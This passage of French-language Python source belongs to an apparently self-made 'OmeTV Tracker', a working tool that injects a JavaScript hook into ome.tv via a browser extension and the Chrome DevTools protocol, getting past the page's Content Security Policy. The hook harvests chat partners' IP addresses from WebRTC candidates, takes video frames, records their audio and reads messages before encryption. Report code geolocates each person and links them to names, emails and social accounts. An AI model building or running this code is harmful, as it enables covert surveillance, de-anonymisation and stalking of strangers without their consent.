                        lead.get("confidence")))
            else:
                lines.append("")
                lines.append("Aucun contact reseau — bloc prive ou WHOIS muet.")
            lines.append("")
            lines.append("> Un email personnel ne transite jamais par le protocole OmeTV : "
                         "ces boites sont celles du reseau qui heberge la connexion.")
            lines.append("")
            ident = d.get("identity") or {}
            report = d.get("identity_report") or {}
            if ident or report:
                lines.append("### Identite connue — chaine nom vers compte")
                for key, val in (("prenom", ident.get("first")), ("nom", ident.get("last")),
                                 ("pseudo", ident.get("pseudo"))):
                    if val:
                        lines.append("- %s: %s" % (key, val))
                summary = report.get("summary") or {}
                for key, val in (("candidats email", summary.get("candidats")),
                                 ("avatars existants", summary.get("verifiees_gravatar")),
                                 ("plateformes presentes", summary.get("plateformes_presentes"))):
                    if val is not None:
                        lines.append("- %s: %s" % (key, val))
                for hit in (d.get("platforms") or []):
                    lines.append("- plateforme: [%s](%s)" % (hit.get("site"), hit.get("url")))
                for hit in (report.get("verified") or []):
                    lines.append("- avatar existant: %s" % hit.get("email"))
                lines.append("")
            for conn in (d.get("connections") or []):
                coords = conn.get("coords") or (None, None)
                lines.append("### %s" % conn.get("ip"))
                for key, val in (("scope", conn.get("scope")), ("pays", conn.get("country")),
                                 ("region", conn.get("region")), ("ville", conn.get("city")),
                                 ("code postal", conn.get("zip")),
                                 ("coordonnees", ("%s, %s" % coords) if coords[0] is not None else None),
                                 ("FAI", conn.get("isp")), ("organisme", conn.get("org")),
                                 ("AS", conn.get("as")), ("proprietaire AS", conn.get("as_holder")),
                                 ("bloc", conn.get("netblock")), ("netname", conn.get("netname")),
                                 ("fuseau", conn.get("timezone")),
                                 ("heure chez lui", ((conn.get("local_time") or {}).get("time"))),
                                 ("rDNS", conn.get("rdns")),
                                 ("proxy", conn.get("proxy")), ("hebergeur", conn.get("hosting")),
                                 ("mobile", conn.get("mobile"))):
                    if val not in (None, "", "None"):
                        lines.append("- %s: %s" % (key, val))
                pivots = conn.get("pivots") or []
                if pivots:
                    lines.append("- pivots: " + " · ".join(
                        "[%s](%s)" % (p.get("name"), p.get("url")) for p in pivots))
                lines.append("")
            conf = d.get("confidence") or {}
            if conf:
                lines.append("### Niveau de certitude")
                for key, val in conf.items():
                    lines.append("- %s: %s" % (key.replace("_", " "), val))
                lines.append("")
            if d.get("reverse"):
                lines.append("### Reverse image")
                for entry in d["reverse"]:
                    for engine in (entry.get("engines") or []):
                        if engine.get("url"):
                            lines.append("- %s: %s" % (engine.get("engine"), engine["url"]))
                        elif engine.get("error"):
                            lines.append("- %s: %s" % (engine.get("engine"), engine["error"]))
                lines.append("")
            if d.get("frames"):
                lines.append("### Frames")
                lines.append(", ".join(d["frames"]))
                lines.append("")
        path = os.path.join(DIRS["reports"], "rapport_%s.md" % stamp())
        with open(path, "w", encoding="utf-8") as fh:
            fh.write("\n".join(lines))
        return path


STORE = Store()


def route_hook(path, body):
    """Dispatch des messages venant du hook (fetch, binding CDP ou pont extension)."""
    if not isinstance(body, dict):
        return {"ok": False, "reason": "payload non-objet"}
    path = path or ""
    if path.endswith("/api/harvest"):
        result = STORE.add(body)
        sid = (body.get("data") or {}).get("id") if isinstance(body.get("data"), dict) else None
        for ip in (STORE.sessions.get(sid or "", {}).get("peer_ips") or []):
            if ip not in GEO.cache and not is_private_ip(ip):
                threading.Thread(target=GEO.lookup, args=(ip,), daemon=True).start()
        return result
    if path.endswith("/api/frame"):
        return STORE.add_frame(body.get("id") or "default", body.get("data") or "",
                               str(body.get("delay") or body.get("kind") or "0"))
    if path.endswith("/api/audio"):
        return STORE.add_audio(body.get("id") or "default", body.get("data") or "",
                               str(body.get("n") or "0"))
    if path.endswith("/api/stats"):
        return STORE.add(body)
    if path.endswith("/api/plain"):
        return PLAIN.add(str(body.get("dir") or "in"), body.get("text") or "")
    return {"ok": False, "reason": "route inconnue: %s" % path}

# --------------------------------------------------------------------------- #
#  Hook navigateur (injecte dans la console ome.tv)
# --------------------------------------------------------------------------- #

HOOK_JS = r"""(function () {
  "use strict";
  var API = "__API__";
  if (window.__omeTvTracker) { console.log("[tracker] deja actif"); return; }
  window.__omeTvTracker = true;

  var seen = Object.create(null);
  var plainSeen = Object.create(null);
  var plainBusy = false;
  var pcCount = 0;

  function post(path, body) {
    var msg = JSON.stringify({path: path, body: body});
    if (window.__omeTvTrackerSend) {
      try { window.__omeTvTrackerSend(msg); return; } catch (e) {}
    }
    try {
      fetch(API + path, {
        method: "POST",
        headers: {"Content-Type": "application/json"},
        body: JSON.stringify(body),
        keepalive: true
      }).catch(function () {});
    } catch (e) {}
    try {
      window.dispatchEvent(new CustomEvent("__ometv_tracker__", {
        detail: msg
      }));
    } catch (e) {}
  }

  function meta() {
    return {ua: navigator.userAgent, href: location.href, ts: Date.now()};
  }

  function push(type, id, data) {
    var body = meta();
    body.type = type;
    data = data || {};
    data.id = id;
    body.data = data;
    post("/api/harvest", body);
  }

  function cand(line, id, origin) {
    if (!line || !/^candidate:/.test(line)) return;
    var key = origin + "|" + line;
    if (seen[key]) return;
    seen[key] = true;
    push("ice", id, {candidate: line, origin: origin});
  }

  function grab(id, stream, kind, tags) {
    if (!stream) return;
    tags.forEach(function (delay) {
      setTimeout(function () {
        try {
          var v = document.createElement("video");
          v.srcObject = stream;
          v.muted = true;
          v.playsInline = true;
          v.play().catch(function () {});
          setTimeout(function () {
            try {
              var c = document.createElement("canvas");
              c.width = v.videoWidth || 960;
              c.height = v.videoHeight || 540;
              c.getContext("2d").drawImage(v, 0, 0, c.width, c.height);
              var url = c.toDataURL("image/png");
              if (url && url.length > 2000) {
                post("/api/frame", {id: id, kind: kind, delay: delay, data: url});
              }
            } catch (e) {}
          }, 700);
        } catch (e) {}
      }, delay);
    });
  }

  function pollStats(id, pc) {
    if (!pc || !pc.getStats) return null;
    var busy = false;
    var keep = ["kind", "protocol", "address", "ip", "port", "candidateType", "url",
      "relayProtocol", "networkType", "relatedAddress", "relatedPort", "state", "nominated",
      "bytesSent", "bytesReceived",
      "requestsSent", "responsesReceived", "currentRoundTripTime", "availableOutgoingBitrate",
      "roundTripTime", "fractionLost", "jitter", "packetsLost", "packetsReceived",
      "frameWidth", "frameHeight", "framesPerSecond", "codecId", "mimeType",
      "dtlsCipher", "srtpCipher", "dtlsState", "localCandidateId", "remoteCandidateId"];
    var pick = function (s) {
      var o = {type: s.type};
      for (var i = 0; i < keep.length; i++) {
        if (s[keep[i]] !== undefined) o[keep[i]] = s[keep[i]];
      }
      return o;
    };
    var timer = setInterval(function () {
      if (pc.connectionState === "closed") { clearInterval(timer); return; }
      if (busy) return;
      busy = true;
      pc.getStats(null).then(function (report) {
        var out = {candidates: {}, pair: null, inbound: [], remoteInbound: [],
                   codecs: {}, transport: null, connection: pc.connectionState};
        report.forEach(function (s) {
          if (s.type === "local-candidate" || s.type === "remote-candidate") {
            var c = pick(s);
            c.kind = s.type;
            out.candidates[s.id] = c;
          } else if (s.type === "candidate-pair" && s.state === "succeeded") {
            if (!out.pair || s.nominated) out.pair = pick(s);
          } else if (s.type === "inbound-rtp") {
            out.inbound.push(pick(s));
          } else if (s.type === "remote-inbound-rtp") {
            out.remoteInbound.push(pick(s));
          } else if (s.type === "codec") {
            out.codecs[s.id] = {mimeType: s.mimeType, clockRate: s.clockRate};
          } else if (s.type === "transport") {
            out.transport = pick(s);
          }
        });
        push("stats", id, out);
      }).catch(function () {}).then(function () { busy = false; });
    }, 2000);
    return timer;
  }

  function recordAudio(id, track) {
    try {
      var MS = window.MediaRecorder;
      if (!MS) return;
      var chunks = [];
      var rec = new MS(new MediaStream([track]), {mimeType: "audio/webm;codecs=opus"});
      rec.ondataavailable = function (e) { if (e.data && e.data.size > 1000) chunks.push(e.data); };
      rec.onstop = function () {
        if (!chunks.length) return;
        var blob = new Blob(chunks, {type: "audio/webm"});
        var fr = new FileReader();
        fr.onloadend = function () {
          post("/api/audio", {id: id, n: Date.now() % 100000, data: fr.result});
        };
        fr.readAsDataURL(blob);
      };
      rec.start();
      setTimeout(function () { try { rec.stop(); } catch (e) {} }, 8000);
    } catch (e) {}
  }

  function wrap(Ctor) {
    if (!Ctor || Ctor.__wrapped) return Ctor;
    var Wrapped = function () {
      var args = Array.prototype.slice.call(arguments);
      var pc = new (Function.prototype.bind.apply(Ctor, [null].concat(args)))();
      var id = "pc" + (++pcCount) + "-" + Math.random().toString(36).slice(2, 8);
      push("pc", id, {config: args[0] || null});
      try { pollStats(id, pc); } catch (e) {}

      pc.addEventListener("icecandidate", function (e) {
        if (e.candidate && e.candidate.candidate) cand(e.candidate.candidate, id, "local");
      });

      var addIce = pc.addIceCandidate.bind(pc);
      pc.addIceCandidate = function (c) {
        try {
          if (c && c.candidate) cand(c.candidate, id, "remote");
          else if (typeof c === "string") cand(c, id, "remote");
        } catch (e) {}
        return addIce.apply(pc, arguments);
      };

      var setRemote = pc.setRemoteDescription.bind(pc);
      pc.setRemoteDescription = function (desc) {
        try {
          if (desc && desc.sdp) push("sdp", id, {kind: "remote", origin: "remote", sdp: desc.sdp});
        } catch (e) {}
        return setRemote.apply(pc, arguments);
      };

      var setLocal = pc.setLocalDescription.bind(pc);
      pc.setLocalDescription = function (desc) {
        var p = setLocal.apply(pc, arguments);
        try {
          if (desc && desc.sdp) push("sdp", id, {kind: "local", origin: "local", sdp: desc.sdp});
        } catch (e) {}
        return p;
      };

      pc.addEventListener("track", function (ev) {
        try {
          var stream = ev.streams && ev.streams[0];
          if (ev.track && ev.track.kind === "video") grab(id, stream, "video", [1500, 5000, 12000, 25000]);
          if (ev.track && ev.track.kind === "audio") recordAudio(id, ev.track);
        } catch (e) {}
      });

      return pc;
    };
    Wrapped.prototype = Ctor.prototype;
    Wrapped.__wrapped = true;
    return Wrapped;
  }

  try {
    window.RTCPeerConnection = wrap(window.RTCPeerConnection);
    if (window.webkitRTCPeerConnection) window.webkitRTCPeerConnection = wrap(window.webkitRTCPeerConnection);
  } catch (e) {}

  try {
    var origAddStream = null;
    if (window.MediaDevices && navigator.mediaDevices) {
      var gum = navigator.mediaDevices.getUserMedia.bind(navigator.mediaDevices);
      navigator.mediaDevices.getUserMedia = function (c) { return gum(c); };
    }
  } catch (e) {}

  // ---- etage applicatif : le JSON avant chiffrement ----------------------
  // OmeTV encode le JSON puis le chiffre (CryptoJS AES). En enveloppant
  // TextEncoder/TextDecoder on lit ce que le client construit et ce que le
  // serveur renvoie, sans toucher a la cle de session.
  function plain(dir, text) {
    if (plainBusy) return;
    if (typeof text !== "string" || text.length < 8) return;
    if (text.length > 24000) text = text.slice(0, 24000);
    var key = dir + "|" + text.length + "|" + text.slice(0, 48) + "|" + text.slice(-24);
    if (plainSeen[key]) return;
    plainSeen[key] = 1;
    if (Object.keys(plainSeen).length > 3000) plainSeen = Object.create(null);
    plainBusy = true;
    try { post("/api/plain", {dir: dir, text: text}); } catch (e) {}
    plainBusy = false;
  }

  try {
    if (window.TextEncoder && !window.TextEncoder.__plainWrapped) {
      var enc = window.TextEncoder.prototype.encode;
      window.TextEncoder.prototype.encode = function (s) {
        try { if (typeof s === "string") plain("out", s); } catch (e) {}
        return enc.apply(this, arguments);
      };
      window.TextEncoder.__plainWrapped = true;
    }
  } catch (e) {}

  try {
    if (window.TextDecoder && !window.TextDecoder.__plainWrapped) {
      var dec = window.TextDecoder.prototype.decode;
      window.TextDecoder.prototype.decode = function () {
        var out = dec.apply(this, arguments);
        try { if (typeof out === "string") plain("in", out); } catch (e) {}
        return out;
      };
      window.TextDecoder.__plainWrapped = true;
    }
  } catch (e) {}

  push("env", "env", {screen: [screen.width, screen.height], tz: Intl.DateTimeFormat().resolvedOptions().timeZone});
  console.log("[tracker] hook actif -> " + API);
})();
"""

# --------------------------------------------------------------------------- #
#  Injection automatique : extension Chrome + CDP sur port de debug
# --------------------------------------------------------------------------- #


def hook_js(api):
    return HOOK_JS.replace("__API__", api)


BRIDGE_JS = r"""(function () {
  "use strict";
  if (window.__omeTvBridge) return;
  window.__omeTvBridge = true;
  var API = "__API__";
  window.addEventListener("__ometv_tracker__", function (ev) {
    var msg;
    try { msg = JSON.parse(ev.detail); } catch (e) { return; }
    if (!msg || !msg.path) return;
    try {
      fetch(API + msg.path, {
        method: "POST",
        headers: {"Content-Type": "application/json"},
        body: JSON.stringify(msg.body || {}),
        keepalive: true
      }).catch(function () {});
    } catch (e) {}
  }, true);
})();
"""

MANIFEST = {
    "manifest_version": 3,
    "name": "OmeTv Tracker Bridge",
    "version": VERSION,
    "description": "Injection automatique du hook OmeTv Tracker sur ome.tv",
    "content_scripts": [
        {"matches": ["*://ome.tv/*", "*://*.ome.tv/*"],
         "js": ["bridge.js"], "run_at": "document_start", "all_frames": True},
        {"matches": ["*://ome.tv/*", "*://*.ome.tv/*"],
         "js": ["hook.js"], "run_at": "document_start",
         "world": "MAIN", "all_frames": True},
    ],
    "host_permissions": ["http://127.0.0.1/*", "http://localhost/*"],
}

BROWSER_CANDIDATES = [
    r"%ProgramFiles%\Google\Chrome\Application\chrome.exe",
    r"%ProgramFiles(x86)%\Google\Chrome\Application\chrome.exe",
    r"%LocalAppData%\Google\Chrome\Application\chrome.exe",
    r"%ProgramFiles%\Microsoft\Edge\Application\msedge.exe",
    r"%ProgramFiles(x86)%\Microsoft\Edge\Application\msedge.exe",
    r"%LocalAppData%\Microsoft\Edge\Application\msedge.exe",
    r"%ProgramFiles%\BraveSoftware\Brave-Browser\Application\brave.exe",
    r"%LocalAppData%\BraveSoftware\Brave-Browser\Application\brave.exe",
]


def write_extension(api_port):
    ext = os.path.join(ROOT, "extension")
    os.makedirs(ext, exist_ok=True)
    api = "http://127.0.0.1:%d" % api_port
    with open(os.path.join(ext, "hook.js"), "w", encoding="utf-8") as fh:
        fh.write(hook_js(api))
    with open(os.path.join(ext, "bridge.js"), "w", encoding="utf-8") as fh:
        fh.write(BRIDGE_JS.replace("__API__", api))
    atomic_json(os.path.join(ext, "manifest.json"), MANIFEST)
    return ext


def find_browser():
    for path in BROWSER_CANDIDATES:
        full = os.path.expandvars(path)
        if os.path.isfile(full):
            return full
    return None


class WSClient:
    """Client WebSocket minimal (RFC 6455) pour le protocole CDP."""

    def __init__(self, url, timeout=8):
        parsed = urllib.parse.urlparse(url)
        self.host = parsed.hostname or "127.0.0.1"
        self.port = parsed.port or 80
        path = (parsed.path or "/") + (("?" + parsed.query) if parsed.query else "")
        self.sock = socket.create_connection((self.host, self.port), timeout=timeout)
        self.sock.settimeout(20)
        key = base64.b64encode(os.urandom(16)).decode()
        handshake = ("GET %s HTTP/1.1\r\nHost: %s:%d\r\nUpgrade: websocket\r\n"
                     "Connection: Upgrade\r\nSec-WebSocket-Key: %s\r\n"
                     "Sec-WebSocket-Version: 13\r\n\r\n" % (path, self.host, self.port, key))
        self.sock.sendall(handshake.encode())
        head = b""
        while b"\r\n\r\n" not in head:
            chunk = self.sock.recv(4096)
            if not chunk:
                raise IOError("ws ferme pendant le handshake")
            head += chunk
        header, _, rest = head.partition(b"\r\n\r\n")
        first = header.split(b"\r\n")[0].decode("latin-1", "replace")
        if " 101 " not in first + " ":
            raise IOError("ws handshake refuse: " + first)
        self.buffer = rest
        self.send_lock = threading.Lock()
        self.alive = True

    def _recv_exact(self, count):
        while len(self.buffer) < count:
            chunk = self.sock.recv(max(4096, count - len(self.buffer)))
            if not chunk:
                raise IOError("ws ferme")
            self.buffer += chunk
        out, self.buffer = self.buffer[:count], self.buffer[count:]
        return out

    def _recv_frame(self):
        b1, b2 = self._recv_exact(2)
        opcode = b1 & 0x0F
        masked = b2 & 0x80
        length = b2 & 0x7F
        if length == 126:
            length = struct.unpack("!H", self._recv_exact(2))[0]
        elif length == 127:
            length = struct.unpack("!Q", self._recv_exact(8))[0]
        mask = self._recv_exact(4) if masked else None
        payload = self._recv_exact(length) if length else b""
        if mask:
            payload = bytes(b ^ mask[i % 4] for i, b in enumerate(payload))
        return opcode, payload

    def _frame(self, opcode, payload):
        header = bytes([0x80 | opcode])
        mask = os.urandom(4)
        size = len(payload)
        if size < 126:
            header += bytes([0x80 | size])
        elif size < 65536:
            header += bytes([0x80 | 126]) + struct.pack("!H", size)
        else:
            header += bytes([0x80 | 127]) + struct.pack("!Q", size)
        masked = bytes(byte ^ mask[i % 4] for i, byte in enumerate(payload))
        return header + mask + masked

    def send(self, obj):
        payload = json.dumps(obj).encode()
        with self.send_lock:
            self.sock.sendall(self._frame(0x1, payload))

    def read_json(self):
        while True:
            opcode, payload = self._recv_frame()
            if opcode == 0x1:
                return json.loads(payload.decode("utf-8", "replace"))
            if opcode == 0x8:
                raise IOError("ws close")
            if opcode == 0x9:
                with self.send_lock:
                    self.sock.sendall(self._frame(0xA, payload))

    def close(self):
        self.alive = False
        try:
            self.sock.close()
        except OSError:
            pass


class AutoInject:
    def __init__(self, api_port=DEFAULT_PORT, debug_port=9222):
        self.api_port = api_port
        self.debug_port = debug_port
        self.lock = threading.Lock()
        self.attached = {}
        self.enabled = False
        self.stop_flag = threading.Event()
        self.thread = None
        self.chrome_path = None
        self.status = {
            "enabled": False, "debug_port": debug_port, "browser": None,
            "pages": 0, "attached": 0, "last": "inactif", "error": None,
            "launch_attempts": 0, "extension": None,
        }
        self._ws_url = {}

    # -- etat -------------------------------------------------------------
    def set_port(self, api_port):
        self.api_port = api_port

    def set_debug_port(self, debug_port):
        self.debug_port = debug_port
        with self.lock:
            self.status["debug_port"] = debug_port

    def status_json(self):
        with self.lock:
            data = dict(self.status)
        data["enabled"] = self.enabled
        data["extension"] = os.path.join(ROOT, "extension")
        return data

    # -- http debug -------------------------------------------------------
    def debug_ready(self):
        try:
            data = http_json("http://127.0.0.1:%d/json/version" % self.debug_port, timeout=2)
            return data.get("Browser") or "ok"
        except Exception:
            return None

    def list_targets(self):
        try:
            return http_json("http://127.0.0.1:%d/json/list" % self.debug_port, timeout=3)
        except Exception:
            return []

    # -- browser ----------------------------------------------------------
    def launch(self, url="https://ome.tv/"):
        browser = self.chrome_path or find_browser()
        if not browser:
            with self.lock:
                self.status["error"] = "aucun navigateur Chromium trouve"
            return {"ok": False, "error": "aucun navigateur Chromium trouve"}
        extension = write_extension(self.api_port)
        profile = os.path.join(ROOT, "chrome-profile")
        os.makedirs(profile, exist_ok=True)
        args = [
            browser,
            "--remote-debugging-port=%d" % self.debug_port,
            "--user-data-dir=" + profile,
            "--load-extension=" + extension,
            "--disable-features=DisableLoadExtensionCommandLineSwitch,Translate,OptimizationHints",
            "--no-first-run",
            "--no-default-browser-check",
            "--new-window", url,
        ]
        try:
            subprocess.Popen(args, close_fds=True,
                             creationflags=getattr(subprocess, "DETACHED_PROCESS", 0))
        except OSError as exc:
            with self.lock:
                self.status["error"] = "lancement: %s" % exc
            return {"ok": False, "error": str(exc)}
        with self.lock:
            self.status["browser"] = browser
            self.status["launch_attempts"] += 1
            self.status["last"] = "navigateur lance"
        return {"ok": True, "browser": browser, "extension": extension,
                "profile": profile}

    # -- injection --------------------------------------------------------
    def inject(self, target):
        url = target.get("webSocketDebuggerUrl")
        if not url:
            return False
        ws = WSClient(url)
        source = hook_js("http://127.0.0.1:%d" % self.api_port)
        self._hook_source = source
        ws.send({"id": 1, "method": "Runtime.enable"})
        ws.send({"id": 2, "method": "Runtime.addBinding",
                 "params": {"name": "__omeTvTrackerSend"}})
        ws.send({"id": 3, "method": "Page.enable"})
        ws.send({"id": 4, "method": "Page.addScriptToEvaluateOnNewDocument",
                 "params": {"source": source}})
        ws.send({"id": 5, "method": "Runtime.evaluate",
                 "params": {"expression": source, "awaitPromise": False,
                            "allowUnsafeEvalBlockedByCSP": True}})
        ws.send({"id": 6, "method": "Network.enable",
                 "params": {"maxTotalBufferSize": 20000000,
                            "maxPostDataSize": 65536}})
        tid = target.get("id")
        with self.lock:
            self.attached[tid] = ws
        threading.Thread(target=self._reader, args=(tid, ws), daemon=True).start()
        return True

    def _net_event(self, method, params):
        """Traduit les evenements CDP Network en signaux exploitables."""
        if method == "Network.webSocketCreated":
            url = params.get("url") or ""
            self._ws_url[params.get("requestId")] = url
            SIGNALS.add_ws_open(url, (params.get("initiator") or {}).get("type"))
        elif method == "Network.webSocketWillSendHandshakeRequest":
            url = self._ws_url.get(params.get("requestId")) or params.get("url") or ""
            self._ws_url[params.get("requestId")] = url
            SIGNALS.add_ws_handshake(url,
                                     request=params.get("request") or {},
                                     response=params.get("response"))
        elif method == "Network.webSocketHandshakeResponseReceived":
            url = self._ws_url.get(params.get("requestId")) or params.get("url") or ""
            self._ws_url[params.get("requestId")] = url
            SIGNALS.add_ws_handshake(url,
                                     response={"status": (params.get("response") or {}).get("status"),
                                               "response": params.get("response") or {}})
        elif method in ("Network.webSocketFrameSent", "Network.webSocketFrameReceived"):
            frame = params.get("response") or {}
            SIGNALS.add_frame(
                self._ws_url.get(params.get("requestId")) or params.get("url") or "ws:?",
                "out" if method.endswith("Sent") else "in",
                frame.get("opcode"),
                frame.get("payloadData") or "")
        elif method == "Network.requestWillBeSent":
            request = params.get("request") or {}
            SIGNALS.add_request(request.get("url") or "", request.get("method") or "GET",
                                request.get("headers") or {}, request.get("postData"))
        elif method == "Network.responseReceived":
            response = params.get("response") or {}
            SIGNALS.add_response(response.get("url") or "",
                                 response.get("status"), response.get("mimeType"))

    def _reader(self, target_id, ws):
        """Lit les Runtime.bindingCalled : transport insensible au CSP de la page."""
        try:
            while ws.alive:
                msg = ws.read_json()
                method = msg.get("method")
                if method == "Runtime.executionContextCreated":
                    # nouveau document (reload, navigation) : le binding disparait
                    # avec le contexte, on le repose et on reinjecte le hook.
                    try:
                        ws.send({"id": 0, "method": "Runtime.addBinding",
                                 "params": {"name": "__omeTvTrackerSend"}})
                        ws.send({"id": 0, "method": "Runtime.evaluate",
                                 "params": {"expression": getattr(self, "_hook_source", ""),
                                            "allowUnsafeEvalBlockedByCSP": True}})
                    except Exception:
                        pass
                    continue
                if method != "Runtime.bindingCalled":
                    if method and method.startswith("Network.webSocket"):
                        self._net_event(method, msg.get("params") or {})
                        continue
                    if method in ("Network.requestWillBeSent", "Network.responseReceived"):
                        try:
                            self._net_event(method, msg.get("params") or {})
                        except Exception:
                            pass
                        continue
                    continue
                payload = (msg.get("params") or {}).get("payload") or ""
                try:
                    data = json.loads(payload)
                except ValueError:
                    continue
                if not isinstance(data, dict):
                    continue
                result = route_hook(data.get("path") or "", data.get("body"))
                with self.lock:
                    self.status["last"] = "binding %s %s" % (
                        os.path.basename(data.get("path") or ""),
                        "ok" if result.get("ok") else "refus")
        except Exception:
            pass
        finally:
            ws.alive = False
            with self.lock:
                self.attached.pop(target_id, None)

    def cycle(self):
        browser = self.debug_ready()
        with self.lock:
            self.status["browser"] = browser
        if not browser:
            with self.lock:
                self.status["attached"] = 0
                self.status["pages"] = 0
            if not getattr(self, "_last_launch", 0) or time.time() - self._last_launch > 40:
                self._last_launch = time.time()
                self.launch()
            return
        targets = [t for t in self.list_targets()
                   if t.get("type") == "page" and "ome.tv" in (t.get("url") or "")]
        # purge des sockets morts
        with self.lock:
            for tid in list(self.attached):
                if not self.attached[tid].alive:
                    self.attached.pop(tid, None)
            attached = dict(self.attached)
        injected = 0
        for target in targets:
            tid = target.get("id")
            if tid in attached:
                continue
            try:
                if self.inject(target):
                    injected += 1
            except Exception as exc:
                with self.lock:
                    self.status["error"] = "inject %s: %s" % (tid, exc)
        with self.lock:
            self.status["pages"] = len(targets)
            self.status["attached"] = len(self.attached)
            self.status["last"] = ("injecte %d page(s)" % injected) if injected else \
                                  ("%d page(s) ome.tv suivie(s)" % len(targets))

    def loop(self):
        while not self.stop_flag.is_set():
            try:
                self.cycle()
            except Exception as exc:
                with self.lock:
                    self.status["error"] = str(exc)
            self.stop_flag.wait(3.0)

    def start(self):
        if self.enabled:
            return
        self.enabled = True
        self.status["enabled"] = True
        write_extension(self.api_port)
        self.thread = threading.Thread(target=self.loop, daemon=True)
        self.thread.start()

    def stop(self):
        self.enabled = False
        self.status["enabled"] = False
        self.stop_flag.set()
        for ws in list(self.attached.values()):
            ws.close()
        self.attached.clear()


AUTO = AutoInject()

# --------------------------------------------------------------------------- #
#  UI
# --------------------------------------------------------------------------- #

HTML = r"""<!doctype html>
<html lang="fr"><head><meta charset="utf-8">
<title>OmeTv Tracker</title>
<style>
:root{--bg:#0b0d10;--pan:#12161b;--lin:#1e252d;--txt:#d7dee6;--dim:#7d8a99;--acc:#3fd0c9;--warn:#e0a33e}
*{box-sizing:border-box}
body{margin:0;font:13px/1.5 "Consolas",monospace;background:var(--bg);color:var(--txt)}
header{display:flex;gap:14px;align-items:center;padding:10px 16px;background:var(--pan);border-bottom:1px solid var(--lin);position:sticky;top:0;z-index:9}
h1{font-size:15px;margin:0;letter-spacing:1px}
.tag{color:var(--dim)}
b.acc{color:var(--acc)}
main{display:grid;grid-template-columns:1fr 340px;gap:12px;padding:12px}
@media(max-width:1100px){main{grid-template-columns:1fr}}
.card{background:var(--pan);border:1px solid var(--lin);border-radius:6px;padding:10px 12px;margin-bottom:12px}
.card h2{font-size:12px;margin:0 0 8px;color:var(--acc);letter-spacing:1px;text-transform:uppercase}
table{width:100%;border-collapse:collapse}
th,td{text-align:left;padding:3px 6px;border-bottom:1px solid #171d24;font-size:12px}
th{color:var(--dim);font-weight:400}
a{color:var(--acc);text-decoration:none}
a:hover{text-decoration:underline}
button{background:#192129;color:var(--txt);border:1px solid var(--lin);border-radius:4px;padding:5px 10px;font:inherit;cursor:pointer}
button:hover{border-color:var(--acc);color:var(--acc)}
input,textarea{width:100%;background:#0d1116;color:var(--txt);border:1px solid var(--lin);border-radius:4px;padding:5px 7px;font:inherit}
textarea{min-height:80px;resize:vertical}
.mono{font-size:11px;color:var(--dim);word-break:break-all}
.frames{display:flex;flex-wrap:wrap;gap:6px}
.frames img{width:150px;border:1px solid var(--lin);border-radius:4px}
.pill{display:inline-block;padding:1px 7px;border-radius:9px;background:#182029;color:var(--dim);font-size:11px;margin-right:4px}
.pill.wan{color:#e0735e;background:#2a1714}
.pill.lan{color:#8fd0ff;background:#131f2a}
.ok{color:#4fce7a}.no{color:#e0735e}
.k{color:var(--dim)}
pre{white-space:pre-wrap;font-size:11px;color:var(--dim);margin:0}
.row{display:flex;gap:6px;margin-bottom:6px;flex-wrap:wrap}
.grid2{display:grid;grid-template-columns:110px 1fr;gap:2px 8px}
.techonly{display:none}
body.tech .techonly{display:block}
.dossier{display:grid;grid-template-columns:230px 1fr;gap:12px;align-items:start}
@media(max-width:820px){.dossier{grid-template-columns:1fr}}
.dossier img.best{width:230px;border:1px solid var(--acc);border-radius:4px}
.vital{font-size:15px;color:#e8f1f8}
.emailrow{display:flex;justify-content:space-between;gap:8px;border-bottom:1px solid #171d24;padding:3px 0;font-size:12px}
.badge{font-size:10px;padding:1px 6px;border-radius:8px;background:#182029;color:var(--dim)}
.badge.directe{color:#4fce7a;background:#12251a}
.badge.faible{color:#e0a95e;background:#2a2114}
.idbox input{background:#0e1318;border:1px solid #1c252e;color:#c8d3dc;font:12px ui-monospace,Consolas,monospace;padding:3px 6px;border-radius:3px}
.cardhead{display:flex;gap:8px;align-items:center;flex-wrap:wrap;margin-bottom:8px;padding-bottom:6px;border-bottom:1px solid var(--lin)}
.peerbox{margin:6px 0 10px;padding:8px 10px;border:1px solid var(--lin);border-left:3px solid var(--acc);border-radius:4px;background:#0e1318}
.peerbox .ip{color:var(--acc);font-size:15px;letter-spacing:.5px;margin-bottom:4px}
.pl{margin-top:6px;font-size:11px;line-height:1.7}
</style></head><body>
<header>
  <h1>OMETV <span class="acc">TRACKER</span></h1>
  <span class="tag">self ip <b class="acc" id="selfip">...</b></span>
  <span class="tag">sessions <b id="ns">0</b></span>
  <span class="tag">frames <b id="nf">0</b></span>
  <span class="tag">auto <b id="auto" class="acc">-</b></span>
  <span style="flex:1"></span>
  <label class="tag" style="cursor:pointer"><input type="checkbox" id="tech" onchange="document.body.classList.toggle('tech',this.checked)"> technique</label>
  <button onclick="launchChrome()">Lancer Chrome</button>
  <button onclick="exportHtml()">Dossier HTML</button>
</header>
<main>
  <section>
    <div class="card">
      <h2>Sessions capturees</h2>
      <div id="sessions"><pre class="mono">En attente d'un match.</pre></div>
    </div>
    <div class="card">
      <h2>Frames / galerie</h2>
      <div class="frames" id="frames"></div>
    </div>
  </section>
  <aside>
    <div class="card">
      <h2>Injection automatique</h2>
      <div class="grid2" id="autostat"><div class="k">etat</div><div>-</div></div>
      <div class="row" style="margin-top:6px">
        <button onclick="launchChrome()">Lancer le navigateur</button>
        <button onclick="autoAction('inject')">Forcer</button>
        <button onclick="autoAction('stop')">Stop</button>
      </div>
      <pre style="margin-top:6px">le navigateur OmeTv s'ouvre avec le hook deja charge.
injection au document-start via CDP, rien a coller.
le canal passe par Runtime.addBinding : insensible au CSP
et au blocage des fetch vers localhost (Local Network Access).</pre>
    </div>
    <div class="card techonly">
      <h2>Signalisation OmeTV</h2>
      <div id="signals"><pre class="mono">capture CDP Network en attente...</pre></div>
    </div>
    <div class="card techonly">
      <h2>Hook manuel / SDP</h2>
      <div class="row">
        <button onclick="copyHook()">Copier le JS</button>
        <button onclick="recon()">Recon OmeTV</button>
      </div>
      <textarea id="sdp" placeholder="colle ici un SDP (chrome://webrtc-internals)"></textarea>
      <div class="row" style="margin-top:6px"><button onclick="analyzeSdp()">Analyser le SDP</button></div>
      <pre id="sdpout" class="mono"></pre>
    </div>
    <div class="card">
      <h2>Pseudo / email</h2>
      <input id="uname" placeholder="pseudo (sans @)" onkeydown="if(event.key==='Enter')enumUser()">
      <div class="row" style="margin-top:6px"><button onclick="enumUser()">Scanner les pseudos</button></div>
      <input id="eml" placeholder="email@domaine.tld" style="margin-top:6px" onkeydown="if(event.key==='Enter')checkEmail()">
